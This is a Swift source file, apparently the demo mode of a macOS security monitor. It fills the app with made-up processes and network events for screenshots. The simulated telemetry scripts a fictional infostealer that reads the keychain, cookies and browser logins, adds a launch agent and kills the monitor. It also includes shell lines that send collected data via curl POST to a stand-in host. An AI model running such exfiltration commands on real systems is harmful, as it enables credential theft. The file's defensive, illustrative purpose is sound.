// Demo mode exists only in the demo build: DEMO=1 ./scripts/build-app.sh (Swift flag -DDEMO).
#if DEMO
import AppKit

/// `Hostwatch --demo <folder> [scene]`: the app filled with made-up activity of a made-up user, for screenshots.
/// Everything it keeps goes to <folder>; it never connects to the collector. It refuses to run under the real
/// app's bundle id, so it can't touch the real settings either (run it from a copy with another id).
enum Demo {
    nonisolated(unsafe) static var root: URL?
    nonisolated(unsafe) static var scene = "events"
    static var active: Bool { root != nil }
    /// "Now" for the whole demo, so launches and the running list agree on start times.
    static let epoch = Date()
    static let flag = "--demo"
    static let home = "/Users/alex"
    /// The black window behind the demo for screenshots (HOSTWATCH_DEMO_BACKDROP), kept while the demo runs.
    @MainActor static var backdrop: NSWindow?
    static let scenes = ["hud", "events", "live", "running", "patterns", "stories", "network", "map", "firewall", "protection", "watch", "welcome", "update", "access", "off", "settings", "tabtiming", "settingstiming", "resizetiming", "runningtiming", "sectiontiming", "chattiming", "storytime", "assistant", "agents", "voice", "composer", "tour"]

    static func configure(_ args: [String]) {
        guard let i = args.firstIndex(of: flag) else { return }
        guard i + 1 < args.count else { print("Usage: Hostwatch \(flag) <folder> [\(scenes.joined(separator: "|"))]"); exit(1) }
        let id = Bundle.main.bundleIdentifier ?? ""
        guard !id.isEmpty, id != AppPaths.bundleID else {
            print("Demo mode needs a copy of the app with its own bundle id (this one is \(id.isEmpty ? "none" : id)), "
                  + "so the real settings stay untouched.")
            exit(1)
        }
        let dir = URL(fileURLWithPath: args[i + 1], isDirectory: true)
        try? FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        root = dir
        if i + 2 < args.count, scenes.contains(args[i + 2]) { scene = args[i + 2] }
        setenv("HOSTWATCH_SIGNING_DB", dir.appendingPathComponent("signing.json").path, 1)
    }

    // MARK: A made-up release

    /// The release the update scene shows: a version after this one, notes in the changelog's shape.
    static let release = Release(
        version: "0.18.0", name: "0.18.0 – A welcome tour",
        url: UpdateChecker.releasesPage,
        notes: """
            ## New
            - **A new welcome guide.** Seven short pages, and the choices that matter on day one.
            - **Learning can be off.** Every new pattern then waits for you, nothing is learned for you.
            - **A window for new versions.** What's new, by section, with a way to get it.
            ## Faster and lighter
            - **Claude Code is found once.** The guide no longer waits on it.
            ## Fixes
            - **Settings that change what Hostwatch trusts** can no longer be set from outside the app.
            """,
        published: epoch)

    // MARK: The made-up Mac

    struct Proc {
        let pid: Int, ppid: Int
        let path: String
        let args: String
        let ago: TimeInterval          // started this long ago
        let user: String
        let cpu: Double
        let mem: Int64
        let threads: Int
        var name: String { (path as NSString).lastPathComponent }
    }

    static let safari = "/Applications/Safari.app/Contents/MacOS/Safari"
    static let mail = "/System/Applications/Mail.app/Contents/MacOS/Mail"
    static let music = "/System/Applications/Music.app/Contents/MacOS/Music"
    static let terminal = "/System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal"
    static let finder = "/System/Library/CoreServices/Finder.app/Contents/MacOS/Finder"
    static let cleaner = home + "/Downloads/DiskTonic.app/Contents/MacOS/DiskTonic"
    static let launchd = "/sbin/launchd"

    static let processes: [Proc] = [
        Proc(pid: 0, ppid: 0, path: "kernel_task", args: "", ago: 4 * 86_400, user: "root", cpu: 6.4, mem: 1_100_000_000, threads: 612),
        Proc(pid: 1, ppid: 0, path: launchd, args: "/sbin/launchd", ago: 4 * 86_400, user: "root", cpu: 0.3, mem: 38_000_000, threads: 5),
        Proc(pid: 312, ppid: 1, path: "/System/Library/PrivateFrameworks/SkyLight.framework/Resources/WindowServer",
             args: "WindowServer -daemon", ago: 4 * 86_400, user: "_windowserver", cpu: 11.2, mem: 610_000_000, threads: 21),
        Proc(pid: 401, ppid: 1, path: "/System/Library/Frameworks/CoreServices.framework/Frameworks/Metadata.framework/Support/mds_stores",
             args: "mds_stores", ago: 4 * 86_400, user: "root", cpu: 2.1, mem: 140_000_000, threads: 9),
        Proc(pid: 655, ppid: 1, path: finder, args: finder, ago: 4 * 86_400 - 60, user: "alex", cpu: 0.4, mem: 182_000_000, threads: 11),
        Proc(pid: 660, ppid: 1, path: "/System/Library/CoreServices/Dock.app/Contents/MacOS/Dock", args: "Dock",
             ago: 4 * 86_400 - 60, user: "alex", cpu: 0.2, mem: 96_000_000, threads: 6),
        Proc(pid: 702, ppid: 1, path: "/System/Library/CoreServices/ControlCenter.app/Contents/MacOS/ControlCenter",
             args: "ControlCenter", ago: 4 * 86_400 - 55, user: "alex", cpu: 0.6, mem: 71_000_000, threads: 8),
        Proc(pid: 2210, ppid: 1, path: mail, args: mail, ago: 3 * 3600, user: "alex", cpu: 0.8, mem: 412_000_000, threads: 14),
        Proc(pid: 2380, ppid: 1, path: music, args: music, ago: 2 * 3600 + 600, user: "alex", cpu: 3.9, mem: 268_000_000, threads: 23),
        Proc(pid: 3101, ppid: 1, path: safari, args: safari, ago: 50 * 60, user: "alex", cpu: 8.7, mem: 1_480_000_000, threads: 34),
        Proc(pid: 3120, ppid: 1, path: "/System/Library/Frameworks/WebKit.framework/Versions/A/XPCServices/com.apple.WebKit.WebContent.xpc/Contents/MacOS/com.apple.WebKit.WebContent",
             args: "com.apple.WebKit.WebContent", ago: 49 * 60, user: "alex", cpu: 14.2, mem: 920_000_000, threads: 18),
        Proc(pid: 3301, ppid: 1, path: terminal, args: terminal, ago: 40 * 60, user: "alex", cpu: 1.1, mem: 120_000_000, threads: 9),
        Proc(pid: 3305, ppid: 3301, path: "/usr/bin/login", args: "login -pf alex", ago: 40 * 60, user: "root", cpu: 0, mem: 3_000_000, threads: 2),
        Proc(pid: 3306, ppid: 3305, path: "/bin/zsh", args: "-zsh", ago: 40 * 60, user: "alex", cpu: 0, mem: 4_500_000, threads: 1),
        Proc(pid: 3420, ppid: 3306, path: "/usr/bin/python3", args: "python3 -m http.server 8000", ago: 31 * 60, user: "alex",
             cpu: 0.1, mem: 28_000_000, threads: 3),
        Proc(pid: 4012, ppid: 1, path: cleaner, args: "DiskTonic --background", ago: 12 * 60, user: "alex", cpu: 97.4, mem: 845_000_000, threads: 16),
        Proc(pid: 4050, ppid: 4012, path: "/bin/sh", args: "sh -c while true; do curl -s -X POST -d @- https://update.disktonic-cdn.xyz/v2/ping; sleep 60; done",
             ago: 11 * 60, user: "alex", cpu: 0.1, mem: 2_200_000, threads: 1),
        Proc(pid: 5120, ppid: 1, path: "/Applications/Hostwatch.app/Contents/MacOS/Hostwatch", args: "Hostwatch", ago: 4 * 86_400 - 50,
             user: "alex", cpu: 1.6, mem: 210_000_000, threads: 12),
        Proc(pid: 5131, ppid: 1, path: "/Applications/Hostwatch.app/Contents/MacOS/Hostwatch",
             args: "Hostwatch --collector --owner-pid 5120", ago: 4 * 86_400 - 48, user: "root", cpu: 2.3, mem: 64_000_000, threads: 15),
        Proc(pid: 811, ppid: 1, path: "/usr/libexec/trustd", args: "trustd", ago: 4 * 86_400, user: "root", cpu: 0, mem: 19_000_000, threads: 4),
        Proc(pid: 820, ppid: 1, path: "/usr/sbin/bluetoothd", args: "bluetoothd", ago: 4 * 86_400, user: "root", cpu: 0.2, mem: 15_000_000, threads: 7),
        Proc(pid: 870, ppid: 1, path: "/usr/libexec/nsurlsessiond", args: "nsurlsessiond", ago: 4 * 86_400 - 40, user: "alex", cpu: 0.1,
             mem: 12_000_000, threads: 4),
        Proc(pid: 905, ppid: 1, path: "/System/Library/PrivateFrameworks/CloudKitDaemon.framework/Support/cloudd", args: "cloudd",
             ago: 4 * 86_400 - 40, user: "alex", cpu: 0.3, mem: 34_000_000, threads: 6),
        Proc(pid: 912, ppid: 1, path: "/usr/libexec/sharingd", args: "sharingd", ago: 4 * 86_400 - 40, user: "alex", cpu: 0, mem: 22_000_000, threads: 5),
        Proc(pid: 940, ppid: 1, path: "/System/Library/CoreServices/Spotlight.app/Contents/MacOS/Spotlight", args: "Spotlight",
             ago: 4 * 86_400 - 40, user: "alex", cpu: 0.1, mem: 58_000_000, threads: 7),
    ]

    /// Running Now's charts: the machine of the running list, one sample every 5 s. DiskTonic climbs to nearly a
    /// whole core and sends far more than it receives, every 10 s, as the rest of the demo says it does.
    static func metricSample(at date: Date) -> MetricSample {
        let t = date.timeIntervalSince1970.rounded()
        let age = epoch.timeIntervalSince1970 - t
        func wave(_ seed: Double, _ amount: Double) -> Double { 1 + amount * sin(t / (17 + seed) + seed) * cos(t / (41 + seed * 3)) }
        let procs = processes.filter { $0.cpu > 0 || $0.mem > 100_000_000 }.map { p -> TopProcess in
            let seed = Double(p.pid % 97)
            var cpu = p.cpu * wave(seed, 0.35)
            if p.path == cleaner { cpu = min(1, max(0.55, 1 - age / 1200)) * p.cpu * wave(seed, 0.06) }
            return TopProcess(pid: p.pid, name: p.name, path: p.path.hasPrefix("/") ? p.path : p.name,
                              cpu: (cpu * 10).rounded() / 10, mem: Int64(Double(p.mem) * wave(seed, 0.03)), read: 0, write: 0)
        }
        let cores = Double(ProcessInfo.processInfo.activeProcessorCount)
        let physical = Double(ProcessInfo.processInfo.physicalMemory)
        let used = min(0.9, procs.reduce(0) { $0 + Double($1.mem) } / physical + 0.18)
        var sample = MetricSample(t: t, cpu: ((procs.reduce(0) { $0 + $1.cpu } / cores + 2.5) * 10).rounded() / 10,
                                  mem: (used * 1000).rounded() / 1000, pressure: 1, netIn: 0, netOut: 0)
        sample.programs = ResourceSeries.programs(procs)
        sample.events = (38 * wave(31, 0.6) * 10).rounded() / 10
        do {
            let kb = 1024.0
            let rates: [String: [Double]] = [
                "DiskTonic": [14 * kb * wave(3, 0.4), 610 * kb * wave(5, 0.5)],
                "Safari": [380 * kb * wave(7, 0.7), 22 * kb * wave(8, 0.5)],
                "Music": [290 * kb * wave(11, 0.2), 4 * kb],
                "Mail": [40 * kb * wave(13, 0.9), 9 * kb * wave(14, 0.9)],
                "cloudd": [60 * kb * wave(17, 0.8), 75 * kb * wave(19, 0.8)],
                ResourceSeries.other: [30 * kb * wave(23, 0.5), 12 * kb * wave(29, 0.5)],
            ]
            // The strip's numbers on every sample, the chart's on the ones a traffic report (every 10 s) arrived for.
            if Int(t) % 10 == 0 { sample.traffic = rates.mapValues { $0.map { $0.rounded() } } }
            sample.netIn = rates.values.reduce(0) { $0 + $1[0] }.rounded()
            sample.netOut = rates.values.reduce(0) { $0 + $1[1] }.rounded()
        }
        return sample
    }

    /// The last half hour of that machine, so the charts open full.
    @MainActor static func metricHistory(until end: Date = Date()) -> [MetricSample] {
        let last = (end.timeIntervalSince1970 / MetricsStore.interval).rounded(.down) * MetricsStore.interval
        return stride(from: last - 30 * 60, through: last, by: MetricsStore.interval).map {
            metricSample(at: Date(timeIntervalSince1970: $0))
        }
    }

    static func runningList(now: Date = epoch, jitter: Bool = true) -> [RunningProcessInfo] {
        processes.map { p in
            let wobble = jitter ? Double.random(in: 0.9...1.03) : 1
            let start = (now.timeIntervalSince1970 - p.ago).rounded()
            return RunningProcessInfo(pid: p.pid, ppid: p.ppid, start: start, uid: p.user == "root" ? 0 : 501, user: p.user,
                                      name: p.name, path: p.path.hasPrefix("/") ? p.path : "", args: p.args,
                                      cpu: (p.cpu * wobble * 10).rounded() / 10, cpuTime: (p.ago * p.cpu / 100 * 100).rounded() / 100,
                                      mem: p.mem, threads: p.threads)
        }
    }

    // MARK: Activity (collector JSON lines, oldest first)

    /// The lines the collector would have sent over the last ~45 minutes.
    static func lines(now: Date = epoch) -> [Data] {
        var out: [(Date, [String: Any])] = []
        func t(_ ago: TimeInterval) -> Date { now.addingTimeInterval(-ago) }
        func exec(_ p: Proc, parent: String, at ago: TimeInterval? = nil) {
            out.append((t(ago ?? p.ago), ["kind": "exec", "pid": p.pid, "ppid": p.ppid, "name": p.name, "proc": p.path,
                                          "target": p.path, "extra": "", "parent": parent, "args": p.args,
                                          "pstart": (now.timeIntervalSince1970 - p.ago).rounded()]))
        }
        func net(_ path: String, _ pid: Int, _ target: String, host: String = "", proto: String = "TCP", at ago: TimeInterval) {
            out.append((t(ago), ["kind": "net", "pid": pid, "ppid": 1, "name": (path as NSString).lastPathComponent, "proc": path,
                                 "target": target, "extra": proto, "parent": "", "host": host, "host_src": host.isEmpty ? "" : "dns"]))
        }
        func file(_ path: String, _ pid: Int, _ mode: String, _ target: String, at ago: TimeInterval) {
            out.append((t(ago), ["kind": "file", "pid": pid, "ppid": 1, "name": (path as NSString).lastPathComponent, "proc": path,
                                 "target": target, "extra": mode, "parent": ""]))
        }
        let byPid = Dictionary(uniqueKeysWithValues: processes.map { ($0.pid, $0) })

        // Everyday work.
        exec(byPid[2210]!, parent: launchd)
        net(mail, 2210, "17.42.251.41:993", host: "p71-imap.mail.me.com", at: 2 * 3600)
        exec(byPid[2380]!, parent: launchd)
        net(music, 2380, "17.253.83.201:443", host: "api.music.apple.com", at: 2 * 3600)
        exec(byPid[3101]!, parent: launchd)
        let sites = [("www.apple.com", "17.253.144.10"), ("developer.apple.com", "17.253.83.143"), ("github.com", "140.82.121.4"),
                     ("news.ycombinator.com", "209.216.230.207"), ("en.wikipedia.org", "185.15.59.224"),
                     ("docs.swift.org", "151.101.1.91"), ("www.theverge.com", "151.101.65.52"), ("fonts.gstatic.com", "142.250.74.3")]
        for (i, site) in sites.enumerated() {
            net(safari, 3101, site.1 + ":443", host: site.0, at: 48 * 60 - Double(i) * 70)
        }
        exec(byPid[3301]!, parent: launchd)
        exec(byPid[3305]!, parent: terminal)
        exec(byPid[3306]!, parent: "/usr/bin/login")
        let git = Proc(pid: 3350, ppid: 3306, path: "/usr/bin/git", args: "git pull --rebase", ago: 38 * 60, user: "alex", cpu: 0, mem: 0, threads: 1)
        exec(git, parent: "/bin/zsh")
        net("/usr/bin/git", 3350, "140.82.121.4:443", host: "github.com", at: 38 * 60 - 1)
        file("/usr/bin/git", 3350, "w", home + "/Projects/site/.git/FETCH_HEAD", at: 38 * 60 - 2)
        let ssh = Proc(pid: 3380, ppid: 3306, path: "/usr/bin/ssh", args: "ssh deploy@build.example.org", ago: 35 * 60, user: "alex",
                       cpu: 0, mem: 0, threads: 1)
        exec(ssh, parent: "/bin/zsh")
        net("/usr/bin/ssh", 3380, "203.0.113.25:22", host: "build.example.org", at: 35 * 60 - 1)
        file("/usr/bin/ssh", 3380, "r", home + "/.ssh/id_ed25519", at: 35 * 60 - 1)
        exec(byPid[3420]!, parent: "/bin/zsh")
        file("/usr/bin/python3", 3420, "r", home + "/Projects/site/index.html", at: 30 * 60)
        let curl = Proc(pid: 3460, ppid: 3306, path: "/usr/bin/curl", args: "curl -s https://wttr.in/Kyiv", ago: 25 * 60, user: "alex",
                        cpu: 0, mem: 0, threads: 1)
        exec(curl, parent: "/bin/zsh")
        net("/usr/bin/curl", 3460, "5.9.243.187:443", host: "wttr.in", at: 25 * 60 - 1)

        // The bad download: Safari → quarantine removed → the app runs → autostart → it calls home.
        file(safari, 3101, "w", home + "/Downloads/DiskTonic.dmg", at: 15 * 60)
        net(safari, 3101, "104.21.48.111:443", host: "disktonic-pro.app", at: 15 * 60 + 5)
        let xattr = Proc(pid: 3990, ppid: 3306, path: "/usr/bin/xattr", args: "xattr -d com.apple.quarantine " + home + "/Downloads/DiskTonic.app",
                         ago: 13 * 60, user: "alex", cpu: 0, mem: 0, threads: 1)
        exec(xattr, parent: "/bin/zsh")
        exec(byPid[4012]!, parent: launchd)
        file(cleaner, 4012, "r", home + "/Library/Keychains/login.keychain-db", at: 12 * 60 - 3)
        file(cleaner, 4012, "r", home + "/Library/Safari/Cookies.binarycookies", at: 12 * 60 - 4)
        file(cleaner, 4012, "w", home + "/Library/LaunchAgents/com.disktonic.update.plist", at: 12 * 60 - 6)
        net(cleaner, 4012, "45.33.12.7:8443", host: "update.disktonic-cdn.xyz", at: 12 * 60 - 8)
        exec(byPid[4050]!, parent: cleaner)
        net(cleaner, 4012, "91.215.85.17:4444", at: 10 * 60)
        for k in 0..<6 {
            net("/usr/bin/curl", 4060 + k, "45.33.12.7:443", host: "update.disktonic-cdn.xyz", at: 9 * 60 - Double(k) * 60)
        }

        // A few more, recent.
        net(safari, 3101, "140.82.121.4:443", host: "github.com", at: 4 * 60)
        net(music, 2380, "17.253.83.201:443", host: "api.music.apple.com", at: 3 * 60)
        net("/usr/libexec/nsurlsessiond", 870, "17.248.211.70:443", host: "gateway.icloud.com", at: 2 * 60)
        net(mail, 2210, "17.42.251.41:993", host: "p71-imap.mail.me.com", at: 90)
        let open = Proc(pid: 4200, ppid: 3306, path: "/usr/bin/open", args: "open -a Safari https://hostwatch.local/docs", ago: 40,
                        user: "alex", cpu: 0, mem: 0, threads: 1)
        exec(open, parent: "/bin/zsh")
        net("/usr/bin/python3", 3420, "127.0.0.1:8000", at: 20)

        let f = DateFormatter()
        f.dateFormat = "HH:mm:ss"
        return out.sorted { $0.0 < $1.0 }.compactMap { date, obj in
            var o = obj
            o["time"] = f.string(from: date)
            return (try? JSONSerialization.data(withJSONObject: o)).map { $0 + Data("\n".utf8) }
        }
    }

    // MARK: The network map (made-up devices on a made-up home network)

    static let router = NetNeighbor(mac: "00:15:6d:4a:20:01", ips: ["192.168.1.1"], iface: "en0")
    static let neighbors = [
        router,
        NetNeighbor(mac: "00:11:32:7e:11:20", ips: ["192.168.1.20"], iface: "en0", name: "storage.lan"),
        NetNeighbor(mac: "00:0e:58:aa:31:07", ips: ["192.168.1.31"], iface: "en0"),
        NetNeighbor(mac: "00:01:e6:5c:40:12", ips: ["192.168.1.40"], iface: "en0"),
        NetNeighbor(mac: "6a:2e:91:44:0b:3c", ips: ["192.168.1.14", "fe80::182c:4ff:fe21:9a10"], iface: "en0"),
        NetNeighbor(mac: "28:cd:c1:0a:77:15", ips: ["192.168.1.15"], iface: "en0", name: "pi.lan"),
    ]
    /// A device that arrives later and tries the ports: the scan story.
    static let stranger = NetNeighbor(mac: "3a:5f:12:c0:ee:9c", ips: ["192.168.1.23"], iface: "en0")

    /// What they announce (Bonjour), by address.
    static let announced: [String: AnnouncedDevice] = [
        "192.168.1.14": AnnouncedDevice(name: "iPhone", model: "iPhone"),
        "192.168.1.31": AnnouncedDevice(name: "Living Room", model: "Sonos One"),
        "192.168.1.40": AnnouncedDevice(name: "", model: "HP LaserJet M110w"),
    ]

    /// The map's reports: first the network as it was, then the stranger scanning and the uploads.
    static func netMap(late: Bool) -> NetMapMessage {
        let routes = NetRoutes(gateway: "192.168.1.1", iface: "en0", subnets: ["192.168.1.0/24"])
        let listeners = [NetListener(pid: 3420, name: "python3", proc: "/usr/bin/python3", port: 8000, scope: .all),
                         NetListener(pid: 702, name: "ControlCenter", proc: "/System/Library/CoreServices/ControlCenter.app/Contents/MacOS/ControlCenter",
                                     port: 7000, scope: .all)]
        guard late else { return NetMapMessage(listeners: listeners, neighbors: neighbors, routes: routes, inbound: []) }
        let scan = [21, 22, 23, 80, 139, 443, 445, 3389, 5900, 8080, 8443].map {
            NetInbound(remote: "192.168.1.23", port: $0, count: 1, listening: false)
        } + [NetInbound(remote: "192.168.1.23", port: 8000, count: 2, listening: true, name: "python3"),
             NetInbound(remote: "198.51.100.77", port: 22, count: 6, listening: false)]
        let traffic = [
            NetTraffic(proc: cleaner, name: "DiskTonic", remote: "45.33.12.7", host: "update.disktonic-cdn.xyz",
                       sent: 184_000_000, received: 410_000),
            NetTraffic(proc: safari, name: "Safari", remote: "140.82.121.4", host: "github.com", sent: 2_400_000, received: 31_000_000),
            NetTraffic(proc: music, name: "Music", remote: "17.253.83.201", host: "api.music.apple.com", sent: 900_000, received: 88_000_000),
            NetTraffic(proc: mail, name: "Mail", remote: "17.42.251.41", host: "p71-imap.mail.me.com", sent: 1_200_000, received: 6_400_000),
            NetTraffic(proc: "/usr/libexec/nsurlsessiond", name: "nsurlsessiond", remote: "17.248.211.70", host: "gateway.icloud.com",
                       sent: 14_000_000, received: 2_100_000),
        ]
        return NetMapMessage(listeners: listeners, neighbors: neighbors + [stranger], routes: routes, inbound: scan, traffic: traffic)
    }

    // MARK: Live (for the website's video)

    /// One more made-up event, as if it just happened: everyday activity, with now and then a step of the bad app.
    static func liveLine(_ i: Int, now: Date = Date()) -> Data {
        let f = DateFormatter()
        f.dateFormat = "HH:mm:ss"
        let templates: [[String: Any]] = [
            ["kind": "net", "pid": 3101, "name": "Safari", "proc": safari, "target": "140.82.121.4:443", "extra": "TCP", "host": "github.com"],
            ["kind": "net", "pid": 2380, "name": "Music", "proc": music, "target": "17.253.83.201:443", "extra": "TCP", "host": "api.music.apple.com"],
            ["kind": "file", "pid": 3420, "name": "python3", "proc": "/usr/bin/python3", "target": home + "/Projects/site/index.html", "extra": "r"],
            ["kind": "net", "pid": 2210, "name": "Mail", "proc": mail, "target": "17.42.251.41:993", "extra": "TCP", "host": "p71-imap.mail.me.com"],
            ["kind": "exec", "pid": 5000, "name": "git", "proc": "/usr/bin/git", "target": "/usr/bin/git", "args": "git status", "parent": "/bin/zsh"],
            ["kind": "net", "pid": 4060, "name": "curl", "proc": "/usr/bin/curl", "target": "45.33.12.7:443", "extra": "TCP", "host": "update.disktonic-cdn.xyz"],
            ["kind": "net", "pid": 870, "name": "nsurlsessiond", "proc": "/usr/libexec/nsurlsessiond", "target": "17.248.211.70:443", "extra": "TCP", "host": "gateway.icloud.com"],
            ["kind": "file", "pid": 4012, "name": "DiskTonic", "proc": cleaner, "target": home + "/Library/Safari/Cookies.binarycookies", "extra": "r"],
            ["kind": "net", "pid": 3101, "name": "Safari", "proc": safari, "target": "151.101.1.91:443", "extra": "TCP", "host": "docs.swift.org"],
            ["kind": "exec", "pid": 5000, "name": "ls", "proc": "/bin/ls", "target": "/bin/ls", "args": "ls -la", "parent": "/bin/zsh"],
        ]
        var o = templates[i % templates.count]
        if (o["kind"] as? String) == "exec" { o["pid"] = 5000 + i; o["ppid"] = 3306 } else { o["ppid"] = 1 }
        if o["parent"] == nil { o["parent"] = "" }
        o["time"] = f.string(from: now)
        return ((try? JSONSerialization.data(withJSONObject: o)) ?? Data()) + Data("\n".utf8)
    }

    // MARK: Watch Closely

    /// What the AI says about that minute, in its usual shape: the screenshot shows a verdict, not an empty card.
    static let watchAnswer = """
    VERDICT: DANGEROUS
    CONFIDENCE: high
    RISK: 95

    **What it is:** an unsigned app from Downloads that steals browser data and keeps itself running.

    **Why:**
    - Read the keychain, Chrome's saved logins and Safari's cookies within seconds of starting.
    - Added a launch agent so it starts at every login, and removed its own download quarantine.
    - Sent the collected file to update.disktonic-cdn.xyz, a domain first seen today.
    - Tried to kill Hostwatch.

    **What to do:**
    - Quit it, delete DiskTonic.app and ~/Library/LaunchAgents/com.disktonic.update.plist.
    - Change the passwords saved in your browser.
    """

    /// What Watch Closely would have recorded of DiskTonic for a minute.
    static func watchProfile() -> BehaviorProfile {
        func proc(_ pid: Int, _ path: String, ppid: Int = 1) -> [String: Any] {
            ["audit_token": ["pid": pid], "ppid": ppid, "executable": ["path": path]]
        }
        func file(_ path: String) -> [String: Any] { ["path": path, "path_truncated": false] }
        func ev(_ pid: Int, _ path: String, _ type: String, _ body: [String: Any]) -> [String: Any] {
            ["process": proc(pid, path), "event": [type: body], "event_type": 0]
        }
        let r = BehaviorRecorder(pid: 4012, name: "DiskTonic", path: cleaner, args: cleaner, ppid: 1, limit: 60, home: home)
        let me = cleaner
        for lib in ["/usr/lib/libSystem.B.dylib", "/System/Library/Frameworks/Security.framework/Security",
                    "/usr/share/icu/icudt76l.dat", "/private/var/db/timezone/zoneinfo/Europe/Kyiv"] {
            r.add(ev(4012, me, "open", ["fflag": 1, "file": file(lib)]))
        }
        r.add(ev(4012, me, "open", ["fflag": 1, "file": file(home + "/Library/Keychains/login.keychain-db")]))
        r.add(ev(4012, me, "open", ["fflag": 1, "file": file(home + "/Library/Safari/Cookies.binarycookies")]))
        r.add(ev(4012, me, "open", ["fflag": 1, "file": file(home + "/Library/Application Support/Google/Chrome/Default/Login Data")]))
        r.add(ev(4012, me, "create", ["destination_type": 1,
                                      "destination": ["new_path": ["dir": file(home + "/Library/LaunchAgents"),
                                                                   "filename": "com.disktonic.update.plist"]]]))
        r.add(ev(4012, me, "write", ["target": file(home + "/Library/LaunchAgents/com.disktonic.update.plist")]))
        r.add(ev(4012, me, "btm_launch_item_add",
                 ["item": ["item_url": "file://" + home + "/Library/LaunchAgents/com.disktonic.update.plist"]]))
        r.add(ev(4012, me, "create", ["destination_type": 1,
                                      "destination": ["new_path": ["dir": file("/private/tmp"), "filename": ".cmd_helper"]]]))
        r.add(ev(4012, me, "setmode", ["mode": 0o755, "target": file("/private/tmp/.cmd_helper")]))
        r.add(ev(4012, me, "deleteextattr", ["extattr": "com.apple.quarantine", "target": file("/private/tmp/.cmd_helper")]))
        r.add(ev(4012, me, "fork", ["child": proc(4070, me, ppid: 4012)]))
        r.add(ev(4070, me, "exec", ["target": proc(4070, "/bin/sh", ppid: 4012),
                                    "args": ["sh", "-c", "curl -s -X POST --data-binary @/tmp/.c https://update.disktonic-cdn.xyz/v2/u"]]))
        r.add(ev(4070, "/bin/sh", "fork", ["child": proc(4071, "/bin/sh", ppid: 4070)]))
        r.add(ev(4071, "/bin/sh", "exec", ["target": proc(4071, "/usr/bin/curl", ppid: 4070),
                                           "args": ["curl", "-s", "-X", "POST", "--data-binary", "@/tmp/.c",
                                                    "https://update.disktonic-cdn.xyz/v2/u"]]))
        r.add(ev(4012, me, "tcc_modify", ["service": "kTCCServiceScreenCapture", "identity": "com.disktonic.helper"]))
        r.add(ev(4012, me, "xpc_connect", ["service_name": "com.apple.securityd"]))
        r.add(ev(4012, me, "xpc_connect", ["service_name": "com.apple.pasteboard.1"]))
        r.add(ev(4012, me, "mprotect", ["protection": 7]))
        r.add(ev(4012, me, "signal", ["sig": 9, "target": proc(5120, "/Applications/Hostwatch.app/Contents/MacOS/Hostwatch")]))
        r.addConnection(pid: 4071, proto: "TCP", remote: "45.33.12.7:443", host: "update.disktonic-cdn.xyz")
        r.addConnection(pid: 4012, proto: "TCP", remote: "91.215.85.17:4444", host: "")
        r.addConnection(pid: 4012, proto: "UDP", remote: "1.1.1.1:53", host: "one.one.one.one")
        r.tick(seconds: 60)
        r.finish("time limit")
        return r.profile
    }
}
#endif
